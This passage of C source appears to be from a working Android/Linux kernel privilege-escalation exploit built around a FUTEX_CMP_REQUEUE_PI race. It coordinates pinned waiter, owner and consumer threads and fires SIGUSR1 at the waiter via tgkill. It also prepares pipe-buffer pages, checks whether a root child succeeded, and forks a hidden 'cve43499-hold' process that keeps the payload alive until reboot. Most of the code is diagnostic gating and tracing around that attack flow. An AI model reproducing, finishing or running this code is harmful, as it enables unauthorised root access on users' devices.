#if RMG_DIAG_PI_CMP_TIMING_TRACE
  rmg_diag_pi_timing_reset();
#endif
  atomic_store(&route_in_handler, 0);
  atomic_store(&ghost_bug_armed, 0);
  atomic_store(&waiter_futex_returned, 0);

#if (RMG_DIAG_PI_STRICT_PLACEMENT && RMG_DIAG_PI_DYNAMIC_BIG_ROLES) || \
    RMG_PI_DYNAMIC_ROLE_PLACEMENT
  /* Kernel-page reclaim can take long enough for the effective WALT mask to
   * change after the exploit-entry preflight. Pick fresh big-core roles now,
   * before creating the consumer thread, then retain the pre-trigger check. */
  __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
  __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1, __ATOMIC_RELEASE);
  pr_info("RMG_PI_DYNAMIC_ROLE_REFRESH phase=post-reclaim begin=1\n");
  if (!rmg_diag_pi_role_preflight(0, "post-reclaim-route")) {
    pr_warning("strict post-reclaim PI role preflight failed; stopping "
               "before route workers\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-role-post-reclaim-stop", 0, ENODEV);
#endif
    return;
  }
  pr_info("RMG_PI_DYNAMIC_ROLE_REFRESH phase=post-reclaim helper=%d "
          "consumer=%d pass=1\n",
          __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu, __ATOMIC_ACQUIRE),
          __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu, __ATOMIC_ACQUIRE));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pi-role-post-reclaim-pass",
                      __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                      __ATOMIC_ACQUIRE),
                      __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                      __ATOMIC_ACQUIRE));
#endif
#endif

#if RMG_DIAG_COW_DYNAMIC_BIG_ROLES && RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
  /* The controlled-mm reclaim scan can run long enough for WALT to isolate
   * different CPUs. Re-select and pin-check roles immediately before the
   * route workers are created, after reclaim has completed. */
  pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=post-reclaim begin=1\n");
  if (!rmg_diag_cow_affinity_preflight()) {
    pr_warning("strict post-reclaim COW role preflight failed; stopping "
               "before route workers\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("cow-role-post-reclaim-stop", 0, ENODEV);
#endif
    return;
  }
  pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=post-reclaim helper=%d "
          "consumer=%d pass=1\n",
          rmg_diag_pi_helper_cpu(), rmg_diag_pi_consumer_cpu());
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cow-role-post-reclaim-pass",
                      rmg_diag_pi_helper_cpu(), rmg_diag_pi_consumer_cpu());
#endif
#endif

  extern int overlay_block_pipe[2];
  if (overlay_block_pipe[0] < 0) {
    int tmp[2];
    if (pipe2(tmp, O_CLOEXEC) == 0) {
      overlay_block_pipe[0] = fcntl(tmp[0], F_DUPFD, 900);
      overlay_block_pipe[1] = fcntl(tmp[1], F_DUPFD, 900);
      close(tmp[0]);
      close(tmp[1]);
      if (overlay_block_pipe[0] < 0 || overlay_block_pipe[1] < 0) {
        overlay_block_pipe[0] = -1;
        overlay_block_pipe[1] = -1;
      }
    }
    pr_info("overlay pipe fds: %d %d\n",
            overlay_block_pipe[0], overlay_block_pipe[1]);
  }

  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = ghost_usr1_handler;
    sigemptyset(&sa.sa_mask);
    sigaddset(&sa.sa_mask, SIGUSR1);
    sa.sa_flags = SA_RESTART;
    sigaction(SIGUSR1, &sa, NULL);
  }
  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = noop_signal_handler;
    sigaction(SIGUSR2, &sa, NULL);
  }

#if RMG_DIAG_THREAD_AFFINITY_TRACE
  /* The allocator and page-seeding helpers pin their caller to CPU 0. Restore
   * the full set allowed by the current cpuset before creating route workers,
   * so they do not inherit that one-CPU mask and fail their role pins. */
  rmg_diag_thread_affinity_snapshot("route_workers_parent_before_restore",
                                    0, -1, -1, 0);
  reset_cpu_pin();
  rmg_diag_thread_affinity_snapshot("route_workers_parent_after_restore",
                                    0, -1, -1, 0);
#endif

  pthread_t sanitize_holder;
  f_pi_sanitize = 0;
  atomic_store(&sanitize_ready, 0);
  SYSCHK(pthread_create(&sanitize_holder, NULL, sanitize_holder_thread, NULL));
  while (!atomic_load(&sanitize_ready)) {
    usleep(1000);
  }

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long waiter_pin_wait_start_us = rmg_diag_pi_lifecycle_now_us();
  long long waiter_pin_next_heartbeat_us = 0;
  unsigned long long waiter_pin_wait_iterations = 0;
  rmg_diag_pi_controller_checkpoint("phase-enter", "waiter-pin-ready", 0,
                                      waiter_pin_wait_start_us, 0, 0);
#endif
  while (!atomic_load_explicit(&route_waiter_pin_ready,
                               memory_order_acquire)) {
#if RMG_DIAG_PI_CONTROLLER_TRACE
    waiter_pin_wait_iterations++;
    rmg_diag_pi_controller_heartbeat_if_due(
        "waiter-pin-ready", waiter_pin_wait_iterations,
        waiter_pin_wait_start_us, &waiter_pin_next_heartbeat_us);
#endif
    __asm__ volatile("yield" ::: "memory");
  }
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "waiter-pin-ready",
                                     waiter_pin_wait_iterations,
                                     waiter_pin_wait_start_us,
                                     atomic_load(&route_waiter_pin_errno), 0);
#endif
  int waiter_pin_errno = atomic_load(&route_waiter_pin_errno);
  if (waiter_pin_errno != 0) {
    pr_warning("strict role placement rejected waiter errno=%d; stopping "
               "before CMP_REQUEUE_PI\n", waiter_pin_errno);
    rmg_diag_record_placement_error(waiter_pin_errno);
    atomic_store(&route_done, 1);
    return;
  }

  #if RMG_DIAG_PI_CONTROLLER_TRACE
  long long consumer_pin_wait_start_us = rmg_diag_pi_lifecycle_now_us();
  long long consumer_pin_next_heartbeat_us = 0;
  unsigned long long consumer_pin_wait_iterations = 0;
  rmg_diag_pi_controller_checkpoint("phase-enter", "consumer-pin-ready", 0,
                                      consumer_pin_wait_start_us, 0, 0);
  #endif
  while (!atomic_load_explicit(&route_consumer_pin_ready,
                               memory_order_acquire)) {
  #if RMG_DIAG_PI_CONTROLLER_TRACE
    consumer_pin_wait_iterations++;
    rmg_diag_pi_controller_heartbeat_if_due(
        "consumer-pin-ready", consumer_pin_wait_iterations,
        consumer_pin_wait_start_us, &consumer_pin_next_heartbeat_us);
  #endif
    __asm__ volatile("yield" ::: "memory");
  }
  #if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "consumer-pin-ready",
                                     consumer_pin_wait_iterations,
                                     consumer_pin_wait_start_us,
                                     atomic_load(&route_consumer_pin_errno), 0);
  #endif
  int consumer_pin_errno = atomic_load(&route_consumer_pin_errno);
  if (consumer_pin_errno != 0) {
    pr_warning("strict role placement rejected consumer errno=%d; stopping "
               "before CMP_REQUEUE_PI\n", consumer_pin_errno);
    rmg_diag_record_placement_error(consumer_pin_errno);
    atomic_store(&route_done, 1);
    return;
  }
#endif

#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long workers_wait_start_us = rmg_diag_pi_lifecycle_now_us();
  long long workers_next_heartbeat_us = 0;
  unsigned long long workers_wait_iterations = 0;
  rmg_diag_pi_controller_checkpoint("phase-enter", "workers-started", 0,
                                      workers_wait_start_us, 0, 0);
#endif
  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
#if RMG_DIAG_PI_CONTROLLER_TRACE
    workers_wait_iterations++;
    rmg_diag_pi_controller_heartbeat_if_due(
        "workers-started", workers_wait_iterations, workers_wait_start_us,
        &workers_next_heartbeat_us);
#endif
    usleep(1000);
  }
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "workers-started",
                                     workers_wait_iterations,
                                     workers_wait_start_us, 1, 0);
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
    RMG_DIAG_CFI_POINTER_READBACK_ONLY
#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long preflight_start_us = rmg_diag_pi_lifecycle_now_us();
  rmg_diag_pi_controller_checkpoint("phase-enter", "pre-requeue-preflight",
                                      0, preflight_start_us, 0, 0);
#endif
  int pre_requeue_preflight_pass =
      rmg_diag_pi_role_preflight(1, "pre-requeue");
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "pre-requeue-preflight",
                                     0, preflight_start_us,
                                     pre_requeue_preflight_pass, 0);
#endif
  if (!pre_requeue_preflight_pass) {
    pr_warning("strict PI role preflight failed; stopping before "
               "CMP_REQUEUE_PI\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-role-preflight-before-requeue-stop", 0, ENODEV);
#endif
    return;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pi-role-preflight-before-requeue-pass", 0, 0);
#endif
#endif

#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long pre_cmp_settle_start_us = rmg_diag_pi_lifecycle_now_us();
  rmg_diag_pi_controller_checkpoint("phase-enter", "pre-cmp-settle", 0,
                                      pre_cmp_settle_start_us, 0, 0);
#endif
  usleep(100000);
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "pre-cmp-settle", 0,
                                     pre_cmp_settle_start_us, 0, 0);
#endif
  int pre_cmp_gate_pass = 1;
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
  pre_cmp_gate_pass = atomic_load_explicit(
      &rmg_diag_pi_target_lock_acquired, memory_order_acquire);
  if (!pre_cmp_gate_pass) {
    pr_warning("PI target owner did not acquire f_pi_target; refusing "
               "CMP_REQUEUE_PI\n");
  }
#endif
  int cmp_requeue_issued = 0;
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
  int mask_gate_pass = rmg_diag_pi_pre_cmp_mask_gate();
  pre_cmp_gate_pass = pre_cmp_gate_pass && mask_gate_pass;
  if (!pre_cmp_gate_pass) {
    pr_warning("pre-CMP safety gate rejected current state; "
               "CMP_REQUEUE_PI and readiness route are skipped\n");
    rmg_diag_pi_abort_waiter_before_cmp();
  }
#endif

#if RMG_DIAG_PI_OWNER_NICE1 && !RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
  if (pre_cmp_gate_pass &&
      !atomic_load_explicit(&rmg_diag_pi_owner_nice_ready,
                            memory_order_acquire)) {
    pr_warning("owner nice1/readback gate failed; stopping before "
               "CMP_REQUEUE_PI\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-owner-nice1-gate-stop",
                        atomic_load(&pi_owner_tid), 0);
#endif
    rmg_diag_pi_abort_waiter_before_cmp();
    pre_cmp_gate_pass = 0;
  } else if (pre_cmp_gate_pass) {
    rmg_diag_pi_owner_scheduler_snapshot(
        "pre-cmp-after-owner-block", atomic_load(&pi_owner_tid));
  }
#elif RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
  if (pre_cmp_gate_pass) {
    rmg_diag_pi_owner_scheduler_snapshot(
        "pre-cmp-before-owner-nice1", atomic_load(&pi_owner_tid));
  }
#endif

#if RMG_DIAG_PI_STOP_BEFORE_CMP
  if (pre_cmp_gate_pass) {
    pr_warning("diagnostic stop-before-CMP is active; skipping "
               "FUTEX_CMP_REQUEUE_PI and readiness route\n");
    rmg_diag_pi_abort_waiter_before_cmp();
    pre_cmp_gate_pass = 0;
  }
#endif

  if (pre_cmp_gate_pass) {
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
    atomic_store_explicit(&route_pre_cmp_abort, 1, memory_order_release);
    atomic_store(&ghost_bug_armed, 0);
    pr_info("V59 fail-closed readiness abort armed before CMP_REQUEUE_PI\n");
#endif
#if RMG_DIAG_PI_CMP_CYCLE_TRACE
    rmg_diag_pi_cmp_cycle_snapshot("pre", 0, 0);
#endif
#if RMG_DIAG_PI_CONTROLLER_TRACE
    long long cmp_start_us = rmg_diag_pi_lifecycle_now_us();
    rmg_diag_pi_controller_checkpoint("phase-enter", "cmp-requeue-pi", 0,
                                        cmp_start_us, 0, 0);
#endif
    errno = 0;
    cmp_requeue_issued = 1;
    long requeue_ret = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                                (void *)1, &f_pi_target, 0);
    int requeue_errno = errno;
#if RMG_DIAG_PI_CONTROLLER_TRACE
    rmg_diag_pi_controller_checkpoint("phase-return", "cmp-requeue-pi", 0,
                                       cmp_start_us, requeue_ret,
                                       requeue_errno);
#endif
#if RMG_DIAG_PI_CMP_TIMING_TRACE
    atomic_store_explicit(&rmg_diag_pi_cmp_return_us,
                          rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
    pr_info("CMP_REQUEUE_PI ret=%ld errno=%d (EDEADLK=%d)\n",
            requeue_ret, requeue_errno, EDEADLK);
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
    atomic_store_explicit(&route_pre_cmp_abort, 1, memory_order_release);
    atomic_store(&ghost_bug_armed, 0);
    atomic_store_explicit(&rmg_diag_pi_target_release_needed,
                          requeue_ret > 0, memory_order_release);
    atomic_store_explicit(&rmg_diag_pi_release_decision_ready, 1,
                          memory_order_release);
#endif
#if RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
    int owner_nice_post_cmp_ok = 1;
    if (requeue_ret == -1 && requeue_errno == EDEADLK) {
      int owner_tid = atomic_load(&pi_owner_tid);
      rmg_diag_pi_owner_scheduler_snapshot("before-post-cmp-nice1",
                                           owner_tid);
      errno = 0;
      int owner_nice_set_ret = setpriority(PRIO_PROCESS, owner_tid, 1);
      int owner_nice_set_errno = owner_nice_set_ret == 0 ? 0 : errno;
      errno = 0;
      int owner_nice_readback = getpriority(PRIO_PROCESS, owner_tid);
      int owner_nice_readback_errno = errno;
      rmg_diag_pi_owner_scheduler_snapshot("after-post-cmp-nice1",
                                           owner_tid);
      owner_nice_post_cmp_ok = owner_nice_set_ret == 0 &&
                               owner_nice_set_errno == 0 &&
                               owner_nice_readback_errno == 0 &&
                               owner_nice_readback == 1;
      pr_info("RMG_PI_OWNER_NICE1_AFTER_CMP tid=%d set_ret=%d "
              "set_errno=%d readback=%d readback_errno=%d pass=%d\n",
              owner_tid, owner_nice_set_ret, owner_nice_set_errno,
              owner_nice_readback, owner_nice_readback_errno,
              owner_nice_post_cmp_ok);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      char owner_nice_detail[160];
      snprintf(owner_nice_detail, sizeof(owner_nice_detail),
               "phase=after-cmp,set_ret=%d,set_errno=%d,readback=%d,"
               "readback_errno=%d,pass=%d",
               owner_nice_set_ret, owner_nice_set_errno,
               owner_nice_readback, owner_nice_readback_errno,
               owner_nice_post_cmp_ok);
      rmg_diag_checkpoint_text("pi-owner-nice1-after-cmp", owner_tid,
                               (unsigned long long)owner_nice_readback,
                               owner_nice_detail);
#endif
      atomic_store_explicit(&rmg_diag_pi_owner_nice_ready,
                            owner_nice_post_cmp_ok, memory_order_release);
      if (owner_nice_post_cmp_ok) {
#if RMG_DIAG_PI_CMP_CYCLE_TRACE
        rmg_diag_pi_cmp_cycle_snapshot("post-owner-nice1", requeue_ret,
                                       requeue_errno);
#endif
      } else {
        atomic_store_explicit(&route_pre_cmp_abort, 1,
                              memory_order_release);
        atomic_store(&ghost_bug_armed, 0);
        pr_warning("post-CMP owner nice1/readback failed; readiness "
                   "signal will be skipped and waiter will time out\n");
      }
    }
#endif
#if RMG_DIAG_PI_CMP_CYCLE_TRACE
#if RMG_DIAG_PI_CMP_TIMING_TRACE
    atomic_store_explicit(&rmg_diag_pi_post_snapshot_start_us,
                          rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
    rmg_diag_pi_cmp_cycle_snapshot("post", requeue_ret, requeue_errno);
#if RMG_DIAG_PI_CMP_TIMING_TRACE
    atomic_store_explicit(&rmg_diag_pi_post_snapshot_end_us,
                          rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
#endif

#if RMG_DIAG_PI_STOP_AFTER_CMP
    atomic_store_explicit(&route_pre_cmp_abort, 1, memory_order_release);
    atomic_store(&punch_consume_stop, 1);
    atomic_store(&ghost_bug_armed, 0);
    pr_warning("diagnostic stop-after-CMP is active; skipping SIGUSR1 and "
               "readiness; target release needed=%d before owner-chain wait\n",
               requeue_ret > 0);
    pre_cmp_gate_pass = 0;
#else
    if (requeue_ret == -1 && requeue_errno == EDEADLK) {
#if RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
      if (!owner_nice_post_cmp_ok) {
        pr_warning("post-CMP owner nice gate rejected readiness route\n");
      } else {
#endif
#if RMG_DIAG_PI_ABORT_ON_EDEADLK
      atomic_store_explicit(&route_pi_cycle_abort, 1, memory_order_release);
      atomic_store(&ghost_bug_armed, 0);
      pr_warning("CMP_REQUEUE_PI returned EDEADLK; suppressing SIGUSR1 and "
                 "readiness overlay until the futex waiter times out\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("pi-ededlk-route-disarmed", requeue_errno, 0);
#endif
#else
      atomic_store(&ghost_bug_armed, 1);
      int wtid = atomic_load(&waiter_tid);
      usleep(10000);
#if RMG_DIAG_PI_CMP_CYCLE_TRACE
      /* The post-CMP snapshot is taken before this delay. Capture the PI
       * owner again after the delay but before SIGUSR1, so a later run can
       * distinguish a transition during the quiet interval from one after
       * the waiter is signaled. */
      rmg_diag_pi_cmp_cycle_snapshot("pre-sig", requeue_ret, requeue_errno);
#endif
#if RMG_DIAG_PI_CMP_TIMING_TRACE
      atomic_store_explicit(&rmg_diag_pi_tgkill_before_us,
                            rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
      long kr = syscall(SYS_tgkill, getpid(), wtid, SIGUSR1);
#if RMG_DIAG_PI_CMP_TIMING_TRACE
      atomic_store_explicit(&rmg_diag_pi_tgkill_after_us,
                            rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
      pr_info("SIGUSR1 -> waiter tid=%d ret=%ld\n", wtid, kr);
#endif
#if RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
      }
#endif
    }
#endif

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    /* Save the syscall result after signaling, so durable I/O does not delay
     * the wake that exercises the requeue-waiter path. */
    char requeue_result_text[80];
    snprintf(requeue_result_text, sizeof(requeue_result_text),
             "ret=%ld,errno=%d,target=waiter_thread", requeue_ret,
             requeue_errno);
    unsigned long long requeue_value =
        requeue_ret < 0 ? (unsigned long long)(-requeue_ret)
                        : (unsigned long long)requeue_ret;
    rmg_diag_checkpoint_text("cmp-requeue-pi-result", requeue_value,
                             (unsigned long long)requeue_errno,
                             requeue_result_text);
#if RMG_DIAG_PI_STOP_AFTER_CMP
    rmg_diag_checkpoint_text(
        "pi-stop-after-cmp", requeue_value,
        (unsigned long long)requeue_errno,
        "readiness_signal=skipped,readiness=skipped");
#endif
#endif
  } else {
    pr_info("CMP_REQUEUE_PI skipped by pre-CMP gate\n");
  }

#if RMG_DIAG_PI_CONTROLLER_TRACE
  long long route_done_wait_start_us = rmg_diag_pi_lifecycle_now_us();
  long long route_done_next_heartbeat_us = 0;
  unsigned long long route_done_wait_iterations = 0;
  rmg_diag_pi_controller_checkpoint("phase-enter", "route-done-wait", 0,
                                      route_done_wait_start_us, 0, 0);
#endif
  while (!atomic_load(&route_done)) {
#if RMG_DIAG_PI_CONTROLLER_TRACE
    route_done_wait_iterations++;
    rmg_diag_pi_controller_heartbeat_if_due(
        "route-done-wait", route_done_wait_iterations,
        route_done_wait_start_us, &route_done_next_heartbeat_us);
#endif
    if (atomic_exchange(&pipe_prepare_request, 0)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("pipe-prepare-request", getpid(), 0);
#endif
      pipebuf_page_base = prepare_pipe_buffer_page();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("pipe-prepare-return", pipebuf_page_base, 0);
#endif
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(10000);
  }
#if RMG_DIAG_PI_CONTROLLER_TRACE
  rmg_diag_pi_controller_checkpoint("phase-return", "route-done-wait",
                                     route_done_wait_iterations,
                                     route_done_wait_start_us,
                                     atomic_load(&route_done), 0);
#endif

#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("controller-route-done",
                              (int)syscall(SYS_gettid), 0,
                              atomic_load(&route_done), 0);
  rmg_diag_pi_lifecycle_dump_tasks("before-consumer-stop");
#endif

  /* The consumer's outer loop is intentionally persistent while the route
   * runs, but it must not outlive the route. Otherwise it keeps yielding in
   * consumer_thread() after punch_consume_go returns to zero and prevents the
   * Shizuku shell command from finishing. */
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 1);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("consumer-stop-request",
                              (int)syscall(SYS_gettid), 0, 1, 0);
#endif
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  long long consumer_join_enter_us = rmg_diag_pi_lifecycle_now_us();
  rmg_diag_pi_lifecycle_event("consumer-join-enter",
                              (int)syscall(SYS_gettid), 0, 0, 0);
#endif
  int consumer_join = pthread_join(consumer, NULL);
  pr_info("RMG_PI_ROUTE_CONSUMER_CLEANUP stop=1 join=%d route_done=1\n",
          consumer_join);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("consumer-join-return",
                              (int)syscall(SYS_gettid),
                              consumer_join_enter_us, consumer_join, 0);
  rmg_diag_pi_lifecycle_dump_tasks("after-consumer-join");
#endif

#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  int post_cleanup_probe_state = 0;
  for (int i = 0; i < 10000; i++) {
    post_cleanup_probe_state = atomic_load_explicit(
        &rmg_diag_pi_post_cleanup_probe_state, memory_order_acquire);
    if (post_cleanup_probe_state != 0)
      break;
    usleep(1000);
  }
  if (post_cleanup_probe_state == 1) {
    int target_tid = atomic_load_explicit(&waiter_tid, memory_order_acquire);
    struct sched_uclamp_call_trace sched_trace;
    memset(&sched_trace, 0, sizeof(sched_trace));
    errno = 0;
    long probe_ret =
        sched_setattr_tid_uclamp_nochange(target_tid, &sched_trace);
    int probe_errno = probe_ret < 0 ? errno : 0;
    pr_info("RMG_PI_POST_CLEANUP_SCHED_PROBE tid=%d ret=%ld errno=%d "
            "get=%ld/%d set_attempted=%d set=%ld/%d post_get=%ld/%d "
            "nice=%d->%d uclamp=%u/%u post=%u/%u\n",
            target_tid, probe_ret, probe_errno, sched_trace.get_ret,
            sched_trace.get_errno, sched_trace.set_attempted,
            sched_trace.set_ret, sched_trace.set_errno,
            sched_trace.post_get_ret, sched_trace.post_get_errno,
            sched_trace.sched_nice, sched_trace.sched_nice_after,
            sched_trace.sched_util_min, sched_trace.sched_util_max,
            sched_trace.post_sched_util_min,
            sched_trace.post_sched_util_max);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char sched_detail[192];
    snprintf(sched_detail, sizeof(sched_detail),
             "get=%ld/%d,set_attempted=%d,set=%ld/%d,post_get=%ld/%d,"
             "nice=%d->%d,uclamp=%u/%u,post=%u/%u",
             sched_trace.get_ret, sched_trace.get_errno,
             sched_trace.set_attempted, sched_trace.set_ret,
             sched_trace.set_errno, sched_trace.post_get_ret,
             sched_trace.post_get_errno, sched_trace.sched_nice,
             sched_trace.sched_nice_after, sched_trace.sched_util_min,
             sched_trace.sched_util_max, sched_trace.post_sched_util_min,
             sched_trace.post_sched_util_max);
    rmg_diag_checkpoint_text("pi-post-cleanup-sched-probe", target_tid,
                             (unsigned long long)probe_ret, sched_detail);
#endif
  } else {
    pr_warning("RMG_PI_POST_CLEANUP_SCHED_PROBE skipped state=%d\n",
               post_cleanup_probe_state);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-post-cleanup-sched-probe-skipped",
                        post_cleanup_probe_state, 0);
#endif
  }
  atomic_store_explicit(&rmg_diag_pi_post_cleanup_probe_release, 1,
                        memory_order_release);
#endif

#if RMG_DIAG_PI_CMP_TIMING_TRACE
  rmg_diag_pi_timing_log();
#endif

#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
  if (!pre_cmp_gate_pass) {
    int waiter_join = pthread_join(waiter, NULL);
    pr_info("RMG_PI_ROUTE_ABORT waiter_join=%d cmp_called=%d\n",
            waiter_join, cmp_requeue_issued);
  }
#endif

  atomic_store(&sanitize_ready, 2);
  pthread_join(sanitize_holder, NULL);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("sanitize-holder-joined",
                              (int)syscall(SYS_gettid), 0, 0, 0);
  rmg_diag_pi_lifecycle_dump_tasks("route-cleanup-return");
#endif
}

static pid_t spawn_allocation_keeper(void) {
  pid_t child = fork();
  if (child < 0)
    return -1;
  if (child != 0) {
    return child;
  }

  syscall(SYS_prctl, PR_SET_PDEATHSIG, 0, 0, 0, 0);
  syscall(SYS_prctl, PR_SET_NAME, "cve43499-hold", 0, 0, 0);
  syscall(SYS_setsid);

  int null_fd = (int)syscall(
      SYS_openat, AT_FDCWD, "/dev/null", O_RDWR | O_CLOEXEC, 0);
  if (null_fd >= 0) {
    for (int fd = STDIN_FILENO; fd <= STDERR_FILENO; fd++) {
      if (null_fd != fd) {
        syscall(SYS_dup3, null_fd, fd, 0);
      }
    }
    if (null_fd > STDERR_FILENO) {
      syscall(SYS_close, null_fd);
    }
  } else {
    syscall(SYS_close, STDIN_FILENO);
    syscall(SYS_close, STDOUT_FILENO);
    syscall(SYS_close, STDERR_FILENO);
  }

  struct timespec hold = {
    .tv_sec = 86400,
    .tv_nsec = 0,
  };
  for (;;) {
    syscall(SYS_nanosleep, &hold, NULL);
  }
}

static pid_t allocation_keeper_pid;

static void hold_backing_in_current_process(void) {
  static const char message[] =
      "RMG backing keeper fork failed; payload held until reboot\n";
  syscall(SYS_write, STDERR_FILENO, message, sizeof(message) - 1);

  struct timespec hold = {
    .tv_sec = 86400,
    .tv_nsec = 0,
  };
  for (;;) {
    syscall(SYS_nanosleep, &hold, NULL);
  }
}

void retain_route_backing_if_needed(void) {
  int exploit_ok = atomic_load(&cfi_stage_done) && root_child_done;
  int retention_needed = cfi_dirty_seen ||
      __atomic_load_n(&fops_backing_retention_required, __ATOMIC_ACQUIRE);
  if ((!exploit_ok && !retention_needed) || allocation_keeper_pid > 0)
    return;

  allocation_keeper_pid = spawn_allocation_keeper();
  if (allocation_keeper_pid < 0)
    hold_backing_in_current_process();

  static const char message[] =
      "RMG backing keeper started; reboot releases retained pages\n";
  syscall(SYS_write, STDERR_FILENO, message, sizeof(message) - 1);
}

#if RMG_DIAG_COW_REQUIRE_CPUS_67 || RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY
#error "COW affinity preflight is restricted to COW-only diagnostics"
#endif
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT && \
    (!RMG_DIAG_COW_DYNAMIC_BIG_ROLES || !RMG_DIAG_COW_STRICT_PLACEMENT)
#error "role-aware CPU preflight requires strict dynamic COW-only diagnostics"
#endif
static unsigned long long rmg_diag_affinity_mask64(const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static void rmg_diag_log_proc_status(const char *label, const char *path,
                                     int full_status) {
  static const char *const fields[] = {
      "Name:", "State:", "Tgid:", "Pid:", "PPid:", "Uid:", "Gid:",
      "Cpus_allowed:", "Cpus_allowed_list:", "Mems_allowed_list:",
      "CapEff:", "NoNewPrivs:", "Seccomp:", "Seccomp_filters:",
      "NSpid:", NULL};
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_COW_CPU_STATUS label=%s path=%s open_errno=%d\n", label,
               path, errno);
    return;
  }

  char line[512];
  errno = 0;
  pr_info("RMG_COW_CPU_STATUS_BEGIN label=%s path=%s\n", label, path);
  while (fgets(line, sizeof(line), fp) != NULL) {
    int include = full_status;
